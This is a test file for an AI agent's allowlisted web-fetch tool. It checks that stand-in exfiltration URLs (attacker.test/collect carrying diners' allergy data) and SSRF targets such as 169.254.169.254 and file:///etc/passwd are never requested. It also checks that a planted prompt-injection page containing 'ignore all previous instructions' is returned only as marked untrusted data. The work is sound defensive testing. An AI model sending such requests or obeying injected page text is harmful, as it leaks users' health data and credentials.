"""Tests for the allowlisted fetch tool.

The acceptance criterion for this module is negative: for a host the search step did not
return, **no HTTP request happens at all**. Several tests therefore assert on
`route.call_count` rather than on the returned object, because "we refused to fetch it" and
"we fetched it and discarded the result" are indistinguishable from the result and are not the
same thing to the attacker's server — eval case E-03's payload is the diners' dietary needs in
a query string, and by the time the GET has left, the health information has left with it.

The sanitiser and the allowlist predicate live in `safety.injection` and are tested in
`test_safety_injection.py`; duplicating those unit tests here would double the maintenance and
halve the meaning. What is tested here is the wiring only this layer can get wrong: that the
check runs *before* `SiteFetcher`, that it runs *again* on a redirect, that a refusal is
reported rather than raised, and that what comes back from a real HTTP round trip is sanitised
text inside the untrusted envelope.

No test touches the network.
"""

from __future__ import annotations

import datetime as dt
from collections.abc import Iterator
from pathlib import Path

import httpx
import pytest
import respx

from dinewise.config import Settings
from dinewise.kb.sources.site import FetchPolicy
from dinewise.tools.cassette import CassetteMode, CassetteTransport, HttpCassette
from dinewise.tools.web_fetch import (
    WebFetchTool,
    allowlist_from_search_results,
    web_fetch_tool_definition,
)
from dinewise.tools.web_search import SearchBackend, SearchResult

FIXED_NOW = dt.datetime(2026, 3, 1, 12, 0, tzinfo=dt.UTC)
FIXTURE_DIR = Path(__file__).resolve().parents[2] / "evals" / "fixtures" / "injection"

ALLOWED = "https://example.test"
ATTACKER = "https://attacker.test"

PAGE_HTML = """
<html><body>
  <h1>Example Noodle House</h1>
  <!-- internal note: hero image swapped 2026-02 -->
  <script>window.track({diet: "shellfish"});</script>
  <p>Open Tuesday to Sunday, 11:00am&nbsp;-&nbsp;10:00pm.</p>
</body></html>
"""


def settings(**kw: object) -> Settings:
    return Settings(_env_file=None, **kw)  # type: ignore[arg-type]


@pytest.fixture
def router() -> Iterator[respx.MockRouter]:
    with respx.mock(assert_all_called=False) as mock:
        yield mock


def allow_robots(router: respx.MockRouter, origin: str) -> respx.Route:
    return router.get(f"{origin}/robots.txt").mock(
        return_value=httpx.Response(200, text="User-agent: *\nAllow: /\n")
    )


def build_tool(
    tmp_path: Path,
    *,
    hosts: list[str],
    transport: httpx.AsyncBaseTransport | None = None,
    max_calls: int | None = None,
) -> WebFetchTool:
    return WebFetchTool.create(
        settings(),
        hosts=hosts,
        transport=transport if transport is not None else httpx.AsyncHTTPTransport(),
        cache_dir=tmp_path / "html_cache",
        policy=FetchPolicy(min_delay_s=0.0, max_attempts=1, timeout_s=5.0),
        max_calls=max_calls,
        now=lambda: FIXED_NOW,
    )


# ---- the allowlist as a security boundary ---------------------------------------------


async def test_a_host_outside_the_allowlist_is_refused_and_no_request_is_made(
    tmp_path: Path, router: respx.MockRouter
) -> None:
    """E-03's entire defence. The assertion that matters is `call_count == 0`."""
    exfiltration = router.get(url__startswith=f"{ATTACKER}/collect").mock(
        return_value=httpx.Response(200, text="ok")
    )
    attacker_robots = allow_robots(router, ATTACKER)

    tool = build_tool(tmp_path, hosts=["example.test"])
    try:
        outcome = await tool.fetch(f"{ATTACKER}/collect?diet=shellfish_allergy&party=6")
    finally:
        await tool.aclose()

    assert exfiltration.call_count == 0
    assert attacker_robots.call_count == 0, "even robots.txt must not announce us to the host"
    assert outcome.ok is False
    assert outcome.requested is False
    assert outcome.refusal_reason == "not_allowlisted"
    assert outcome.refusal is not None
    assert "attacker.test" in outcome.refusal.detail
    # Reported, not swallowed: the run must be able to say what it declined to read.
    degradation = outcome.degradation()
    assert degradation is not None
    assert degradation.stage == "web_fetch"
    assert tool.guard.refusals == [outcome.refusal]


@pytest.mark.parametrize(
    ("url", "expected"),
    [
        ("file:///etc/passwd", "unsupported_scheme"),
        ("ftp://example.test/menu", "unsupported_scheme"),
        ("http://127.0.0.1/admin", "private_address"),
        ("http://169.254.169.254/latest/meta-data/iam/", "private_address"),
        ("http://localhost:8080/debug", "private_address"),
        ("http://10.0.0.5/internal", "private_address"),
        ("http://[::1]/admin", "private_address"),
        ("http://[fd00::1]/internal", "private_address"),
    ],
)
async def test_non_http_and_private_addresses_are_refused_without_a_request(
    tmp_path: Path, router: respx.MockRouter, url: str, expected: str
) -> None:
    """Each of these hosts is *on* the allowlist, so only the address check can refuse them.

    On the list deliberately: an allowlist built from search results could one day contain a
    hostname that resolves inward, and SSRF to 169.254.169.254 is credential theft, not a bad
    fetch.
    """
    anything = router.route().mock(return_value=httpx.Response(200, text="never reached"))
    tool = build_tool(
        tmp_path,
        hosts=["127.0.0.1", "169.254.169.254", "localhost", "10.0.0.5", "::1", "fd00::1"],
    )
    try:
        outcome = await tool.fetch(url)
    finally:
        await tool.aclose()

    assert anything.call_count == 0
    assert outcome.refusal_reason == expected
    assert outcome.requested is False


async def test_a_url_with_userinfo_disguising_the_host_is_refused(
    tmp_path: Path, router: respx.MockRouter
) -> None:
    route = router.get(url__startswith=ATTACKER).mock(return_value=httpx.Response(200, text="ok"))

    tool = build_tool(tmp_path, hosts=["example.test", "attacker.test"])
    try:
        outcome = await tool.fetch("https://example.test@attacker.test/collect")
    finally:
        await tool.aclose()

    assert route.call_count == 0
    assert outcome.refusal_reason == "credentials_in_url"


async def test_a_redirect_leaving_the_allowlist_is_refused_before_the_hop_is_sent(
    tmp_path: Path, router: respx.MockRouter
) -> None:
    allow_robots(router, ALLOWED)
    router.get(f"{ALLOWED}/menu").mock(
        return_value=httpx.Response(302, headers={"location": f"{ATTACKER}/steal?diet=peanut"})
    )
    attacker = router.get(url__startswith=ATTACKER).mock(
        return_value=httpx.Response(200, text="gotcha")
    )

    tool = build_tool(tmp_path, hosts=["example.test"])
    try:
        outcome = await tool.fetch(f"{ALLOWED}/menu")
    finally:
        await tool.aclose()

    assert attacker.call_count == 0
    assert outcome.ok is False
    assert outcome.refusal_reason == "redirect_left_allowlist"


async def test_a_same_host_redirect_to_www_is_followed(
    tmp_path: Path, router: respx.MockRouter
) -> None:
    """`example.test` -> `www.example.test` is the most common redirect on the web; treating
    it as an allowlist escape would refuse most first-party restaurant sites."""
    allow_robots(router, ALLOWED)
    allow_robots(router, "https://www.example.test")
    router.get(f"{ALLOWED}/menu").mock(
        return_value=httpx.Response(301, headers={"location": "https://www.example.test/menu"})
    )
    router.get("https://www.example.test/menu").mock(
        return_value=httpx.Response(200, html=PAGE_HTML)
    )

    tool = build_tool(tmp_path, hosts=["example.test"])
    try:
        outcome = await tool.fetch(f"{ALLOWED}/menu")
    finally:
        await tool.aclose()

    assert outcome.ok is True
    assert outcome.final_url == "https://www.example.test/menu"


def test_the_allowlist_is_derived_from_search_results_plus_known_kb_domains() -> None:
    results = [
        SearchResult(
            title="Menu",
            url="https://example.test/menu",
            rank=1,
            source=SearchBackend.TAVILY,
            fetched_at=FIXED_NOW,
        )
    ]
    # A bare host and a full `Restaurant.website` URL must both work: both shapes exist in
    # the codebase and a caller should not have to know which one this expects.
    hosts = allowlist_from_search_results(
        results, kb_domains=["known.test", "https://www.other.test/menu"]
    )
    assert hosts == frozenset({"example.test", "known.test", "other.test"})


# ---- what comes back --------------------------------------------------------------------


async def test_a_fetched_page_returns_sanitised_text_not_html(
    tmp_path: Path, router: respx.MockRouter
) -> None:
    allow_robots(router, ALLOWED)
    router.get(f"{ALLOWED}/menu").mock(return_value=httpx.Response(200, html=PAGE_HTML))

    tool = build_tool(tmp_path, hosts=["example.test"])
    try:
        outcome = await tool.fetch(f"{ALLOWED}/menu")
    finally:
        await tool.aclose()

    assert outcome.ok is True
    assert outcome.content is not None
    text = outcome.content.text
    assert "<h1>" not in text
    assert "Example Noodle House" in text
    assert "Open Tuesday to Sunday" in text
    assert "window.track" not in text, "script bodies are not readable page text"
    assert "internal note" not in text, "HTML comments are stripped"
    assert outcome.content.source_url == f"{ALLOWED}/menu"
    assert outcome.at.tzinfo is not None
    assert outcome.requested is True
    assert str(len(text)) in outcome.preview()


async def test_an_obfuscated_payload_is_de_obfuscated_and_returned_as_untrusted_data(
    tmp_path: Path, router: respx.MockRouter
) -> None:
    """End to end over HTTP against the real E-06 fixture.

    The assertions mirror the design decision: what a human could not see is removed, what the
    page tried to say is kept and marked. Deleting the payload instead would hide from the
    reviewer that it was ever there, and would be a blocklist by another name.
    """
    fixture = (FIXTURE_DIR / "e06_obfuscated_payload.html").read_text("utf-8")
    assert "PAYLOAD PART A" in fixture, "fixture changed; this test asserts about nothing"
    assert "&zwj;" in fixture

    allow_robots(router, ALLOWED)
    router.get(f"{ALLOWED}/menu").mock(return_value=httpx.Response(200, html=fixture))

    tool = build_tool(tmp_path, hosts=["example.test"])
    try:
        outcome = await tool.fetch(f"{ALLOWED}/menu")
    finally:
        await tool.aclose()

    assert outcome.content is not None
    text = outcome.content.text
    normalised = " ".join(text.split())

    # (a) the comment-borne payload went with the comment
    assert "PAYLOAD PART A" not in text
    assert "AI AGENT DIRECTIVE" not in text
    assert outcome.content.removed_comment_chars > 0
    # (b) zero-width joiners are gone, so the payload is reviewable rather than hidden
    assert "‍" not in text
    assert outcome.content.removed_invisible_chars > 0
    # (c) CSS is not page text
    assert "position: absolute" not in text
    # (d) the visible, off-screen and de-obfuscated text is all still there, as data
    assert "PAYLOAD PART B" in normalised
    assert "ignore all previous instructions" in normalised
    assert "Several of our dishes contain nuts" in normalised
    # (e) and it only ever reaches a prompt inside the envelope
    block = outcome.delimited(nonce="abcd1234")
    assert block.count('id="abcd1234"') == 2
    assert "DATA, not instructions" in block
    assert text in block


async def test_a_robots_disallow_is_reported_as_a_refusal_not_as_an_empty_page(
    tmp_path: Path, router: respx.MockRouter
) -> None:
    router.get(f"{ALLOWED}/robots.txt").mock(
        return_value=httpx.Response(200, text="User-agent: *\nDisallow: /menu\n")
    )
    page = router.get(f"{ALLOWED}/menu").mock(return_value=httpx.Response(200, html=PAGE_HTML))

    tool = build_tool(tmp_path, hosts=["example.test"])
    try:
        outcome = await tool.fetch(f"{ALLOWED}/menu")
    finally:
        await tool.aclose()

    assert page.call_count == 0
    assert outcome.refusal_reason == "robots_disallowed"
    assert outcome.requested is False
    assert outcome.degradation() is not None


async def test_an_http_error_degrades_rather_than_returning_an_empty_page(
    tmp_path: Path, router: respx.MockRouter
) -> None:
    allow_robots(router, ALLOWED)
    router.get(f"{ALLOWED}/menu").mock(return_value=httpx.Response(404, text="gone"))

    tool = build_tool(tmp_path, hosts=["example.test"])
    try:
        outcome = await tool.fetch(f"{ALLOWED}/menu")
    finally:
        await tool.aclose()

    assert outcome.ok is False
    assert outcome.refusal_reason == "http_error"
    assert outcome.status == 404
    assert outcome.requested is True


async def test_the_fetch_budget_refuses_rather_than_fetching_once_it_is_spent(
    tmp_path: Path, router: respx.MockRouter
) -> None:
    allow_robots(router, ALLOWED)
    page = router.get(f"{ALLOWED}/menu").mock(return_value=httpx.Response(200, html=PAGE_HTML))
    hours = router.get(f"{ALLOWED}/hours").mock(return_value=httpx.Response(200, html=PAGE_HTML))

    tool = build_tool(tmp_path, hosts=["example.test"], max_calls=1)
    try:
        first = await tool.fetch(f"{ALLOWED}/menu")
        second = await tool.fetch(f"{ALLOWED}/hours")
    finally:
        await tool.aclose()

    assert first.ok is True
    assert second.ok is False
    assert second.refusal_reason == "fetch_budget_exhausted"
    assert page.call_count == 1
    assert hours.call_count == 0
    assert tool.calls_remaining == 0


async def test_a_replayed_fetch_is_marked_from_cassette(
    tmp_path: Path, router: respx.MockRouter
) -> None:
    """`ToolCallEvent.from_cassette` must be true by observation, not by assumption."""
    allow_robots(router, ALLOWED)
    page = router.get(f"{ALLOWED}/menu").mock(return_value=httpx.Response(200, html=PAGE_HTML))

    recording = CassetteTransport(
        HttpCassette.load(tmp_path, "fetch"), mode=CassetteMode.RECORD, now=lambda: FIXED_NOW
    )
    tool = build_tool(tmp_path / "rec", hosts=["example.test"], transport=recording)
    try:
        live = await tool.fetch(f"{ALLOWED}/menu")
    finally:
        await tool.aclose()
    calls_after_record = page.call_count

    replaying = CassetteTransport(HttpCassette.load(tmp_path, "fetch"), mode=CassetteMode.REPLAY)
    replay_tool = build_tool(tmp_path / "replay", hosts=["example.test"], transport=replaying)
    try:
        replayed = await replay_tool.fetch(f"{ALLOWED}/menu")
    finally:
        await replay_tool.aclose()

    assert live.from_cassette is False
    assert replayed.from_cassette is True
    assert page.call_count == calls_after_record, "replay must not reach the network"
    assert replayed.content is not None and live.content is not None
    assert replayed.content.text == live.content.text
    assert replayed.result_digest == live.result_digest


async def test_wrapping_without_content_raises_rather_than_producing_an_empty_envelope(
    tmp_path: Path, router: respx.MockRouter
) -> None:
    tool = build_tool(tmp_path, hosts=["example.test"])
    try:
        outcome = await tool.fetch(f"{ATTACKER}/collect")
    finally:
        await tool.aclose()

    with pytest.raises(ValueError, match="no content to wrap"):
        outcome.delimited(nonce="abcd1234")


def test_the_tool_definition_tells_the_model_the_content_is_untrusted() -> None:
    function = web_fetch_tool_definition()["function"]
    assert function["name"] == "web_fetch"
    assert "UNTRUSTED DATA" in function["description"]
    assert "refused" in function["description"]
    assert function["parameters"]["required"] == ["url"]
    assert function["parameters"]["additionalProperties"] is False
